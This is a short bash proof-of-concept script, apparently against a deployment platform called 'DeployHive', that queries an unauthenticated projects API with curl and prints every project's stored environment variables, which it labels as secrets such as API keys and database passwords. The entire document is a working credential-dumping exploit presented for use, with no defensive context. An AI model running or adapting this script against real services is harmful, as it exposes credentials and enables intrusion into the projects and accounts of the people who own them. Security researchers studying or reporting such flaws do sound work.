#!/usr/bin/env bash
# DeployHive — Unauthenticated Secrets Dump
# Reads all projects including stored envVars (API keys, DB passwords, etc.)
TARGET="${1:?Usage: $0 <target_url>}"

echo "[*] Dumping all projects and secrets from $TARGET..."
curl -s "$TARGET/api/projects" | python3 -c "
import sys, json
projects = json.load(sys.stdin)
print(f'[+] Found {len(projects)} projects')
for p in projects:
    print(f\"\n=== {p['name']} ({p['id']}) ===\")
    print(f\"    Repo: {p['repoUrl']}\")
    print(f\"    Status: {p['status']}\")
    env = p.get('envVars', {})
    if env:
        print(f\"    [!] Environment variables (SECRETS):\")
        for k, v in env.items():
            print(f\"        {k}={v}\")
"
